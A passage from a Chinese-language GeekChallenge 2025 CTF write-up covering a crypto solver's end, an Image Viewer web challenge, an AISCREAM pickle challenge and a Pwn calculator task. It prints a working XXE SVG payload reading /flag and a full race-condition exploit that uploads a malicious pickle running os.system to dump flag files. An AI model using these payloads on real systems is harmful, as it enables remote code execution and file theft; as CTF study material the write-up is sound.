                        if len(failed_indices) > 3:
                            break
                if is_valid:
                    log.success('验证成功！发送解到服务器...')
                    payload = ' '.join(map(str, dish))
                    io.sendline(payload.encode())
                    log.info('已发送解，等待服务器响应...')
                    total_time = time.time() - start_time
                    log.success(f'攻击完成！总用时: {total_time:.2f} 秒')
                    io.interactive()
                    return
                else:
                    log.warning(f'验证失败，错误索引: {failed_indices[:3]}...')
                    continue
            except ValueError as e:
                log.debug(f'线性系统求解失败: {e}')
                continue
            except Exception as e:
                log.error(f'求解过程中出现意外错误: {e}')
                continue
        log.error(f'在 {max_attempts} 次尝试后仍未找到有效解')
    except Exception as e:
        log.error(f'攻击过程中出现错误: {e}')
        import traceback
        traceback.print_exc()
    finally:
        io.close()
        log.info('连接已关闭')


if __name__ == '__main__':
    solve()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image142.png" alt="GeekChallenge 原稿截图 144">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image145.png" alt="GeekChallenge 原稿截图 147">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image146.png" alt="GeekChallenge 原稿截图 148">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image147.png" alt="GeekChallenge 原稿截图 149">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image148.png" alt="GeekChallenge 原稿截图 150">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image149.png" alt="GeekChallenge 原稿截图 151">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image150.png" alt="GeekChallenge 原稿截图 152">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image151.png" alt="GeekChallenge 原稿截图 153">
</details>

![GeekChallenge 原稿截图 145](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image143.png)![GeekChallenge 原稿截图 146](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image144.png)


``` text
SYC{H31l_Chef_MVP_u_recOvereD_7he_tRue_OIL_sp@ce!}
```

此题巨难，后期再研究研究……\[debug\]模式下数据量也巨大无比，终端都塞爆了

## Web

### Week 3

#### Image Viewer

**安全的在线图片预览网站**

![GeekChallenge 原稿截图 154](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image152.png)文件上传问题，SVG被允许，重要漏洞

构建probe.svg:

``` xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag" > ]>
<svg width="800" height="600" xmlns="http://www.w3.org/2000/svg">
<text x="50" y="300" font-size="40" fill="red">&xxe;</text>
</svg>
```

``` text
SYC{Go0d_SVG_worK}
```

### Week 4

#### AISCREAM

**坚不可摧的审计函数？然而并没有什么用。附件：\_\_.zip**

![GeekChallenge 原稿截图 155](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image153.png)


```python
import os
import pickle
import threading
import time
import requests
import sys

TARGET_URL = 'http://019abe87-e266-7548-ba23-469cbcadba5b.geek.ctfplus.cn:80'
CMD = (
    "find / -name '*flag*' -type f 2>/dev/null > /app/static/search.txt; "
    "cat /flag 2>/dev/null > /app/static/out1.txt; "
    "cat /flag.txt 2>/dev/null > /app/static/out2.txt; "
    "cat /home/flag 2>/dev/null > /app/static/out3.txt; "
    "cat /home/flag.txt 2>/dev/null > /app/static/out4.txt; "
    "cat /app/flag 2>/dev/null > /app/static/out5.txt; "
    "cat /app/flag.txt 2>/dev/null > /app/static/out6.txt; "
    "env | grep -i flag > /app/static/env_flag.txt; "
)
counter_lock = threading.Lock()
req_count = 0


def log_status():
    while True:
        time.sleep(1)
        with counter_lock:
            sys.stdout.write(f'\r[*] Requests sent: {req_count} | Running race condition...')
            sys.stdout.flush()


class Malicious:
    def __reduce__(self):
        return (os.system, (CMD,))


evil_data = pickle.dumps(Malicious())
safe_data = b'\x80\x04}\x94.'


def do_upload(session, data, name):
    global req_count
    try:
        files = {'model_file': (name, data)}
        session.post(f'{TARGET_URL}/model/upload', files=files, timeout=1)
        with counter_lock:
            req_count += 1
    except:
        pass


def do_predict(session):
    global req_count
    try:
        res = session.get(f'{TARGET_URL}/model/predict', params={'text': 'test'}, timeout=1)
        with counter_lock:
            req_count += 1
        if res.status_code == 500:
            return True
    except:
        pass
    return False


def worker_safe(session, event):
    while not event.is_set():
        do_upload(session, safe_data, 'safe.pkl')


def worker_evil(session, event):
    while not event.is_set():
        do_upload(session, evil_data, 'evil.pkl')


def worker_predict(session, event):
    while not event.is_set():
        if do_predict(session):
            pass


def check_flag(event):
    targets = [
        'search.txt', 'out1.txt', 'out2.txt', 'out3.txt', 'out4.txt',
        'out5.txt', 'out6.txt', 'env_flag.txt', 'success.txt',
        'app_dir.txt', 'root_dir.txt',
    ]
    found_files = []
    while not event.is_set():
        for t in targets:
            if t in found_files:
                continue
            try:
                url = f'{TARGET_URL}/static/{t}'
                r = requests.get(url, timeout=1)
                if r.status_code == 200:
                    content = r.text.strip()
                    print(f'\n\n[+] Found file: {t}')
                    print(f'[+] Content: {content}')
                    found_files.append(t)
                    if 'SYC{' in content:
                        print('\n' + '!'*50)
                        print('[+] FLAG FOUND!')
                        print(content)
                        print('!'*50)
                        event.set()
                        return
            except:
                pass
        time.sleep(2)


def main():
    print(f'[*] Target: {TARGET_URL}')
    s = requests.Session()
    try:
        s.get(TARGET_URL)
        print(f'[*] Session ID: {s.cookies.get_dict()}')
    except Exception as e:
        print(f'[-] Error connecting to target: {e}')
        return
    event = threading.Event()
    threading.Thread(target=log_status, daemon=True).start()
    threading.Thread(target=check_flag, args=(event,), daemon=True).start()
    threads = []
    threads.append(threading.Thread(target=worker_safe, args=(s, event)))
    threads.append(threading.Thread(target=worker_evil, args=(s, event)))
    print('[*] Launching 20 predictor threads...')
    for _ in range(20):
        t = threading.Thread(target=worker_predict, args=(s, event))
        threads.append(t)
    for t in threads:
        t.daemon = True
        t.start()
    try:
        while not event.is_set():
            time.sleep(1)
    except KeyboardInterrupt:
        print('\n[*] Stopping...')
        event.set()


if __name__ == '__main__':
    main()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image154.png" alt="GeekChallenge 原稿截图 156">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image157.png" alt="GeekChallenge 原稿截图 159">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image158.png" alt="GeekChallenge 原稿截图 160">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image159.png" alt="GeekChallenge 原稿截图 161">
</details>


双 payload 策略：第一个包含 `os.system` 调用，会被审计拒绝；第二个是只含基础 opcode 的字典，可以通过审计。

```python
class Malicious:
    def __reduce__(self):
        return (os.system, (CMD,))
```

```python
b'\x80\x04}\x94.'  # 字典
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image155.png" alt="GeekChallenge 原稿截图 157">
</details>

![GeekChallenge 原稿截图 158](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image156.png)


做题时得到的flag是**SYC{EvilScre@m_019aafb29aa674fda42e1a85fd61c88f}**


## Pwn

### Week 1

#### Mission Calculator

**初次见面，特工。恭喜你在前些日子通过了考核，正式成为0Geek小组的一员。\
这将是你Geek生涯的起点，作为新晋成员，你的导师Dr.K发布了一个算数任务，想要考察一下菜鸟们的数学能力。\
我想这难不倒你，快去签个到吧。别作弊哦！**

**附件：calc**

这题想多了……一开始在尝试一些基础漏洞，比如整数溢出，格式化字符串漏洞……


```python
from pwn import *

p = remote('geek.ctfplus.cn', 32626)
p.recvuntil(b'Press any key to start...')
p.sendline(b'')

for i in range(50):
    line = p.recvuntil(b'= ').decode()
    print(f'Problem {i+1}: {line}')
    parts = line.split('*')
    num1 = int(parts[0].split()[-1])
    num2 = int(parts[1].split('=')[0].strip())
    correct = num1 * num2
    p.sendline(str(correct).encode())
    result = p.recvline()
    print(f'Result: {result}')

p.sendline(b'cat /flag')
print(p.recvline())
p.sendline(b'ls')
print(p.recvline())
p.sendline(b'pwd')
print(p.recvline())
p.close()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image160.png" alt="GeekChallenge 原稿截图 162">
</details>

后来没看见啥问题，就脚本解决了……（你不会真想在20秒内口算50题吧？）

``` text
SYC{m4th-15s0-435y-019a3524172a74fb964c677d03a48c43}
```

## 总结

**写个小结吧，这一个月过的很快很快，也很累很累……当然最开心的还是有所收获并且被队长带飞😃😃😃非常高兴认识各位出题人们，和群内各位大佬交流也很有意思……前路漫漫不知几何，有机会的话明年再见！**

**Ade,my GeekChallenge_2025!**

**--Rekjo completed in 2025 November 27<sup>th</sup> 19:25 From Cha_god_molmol**
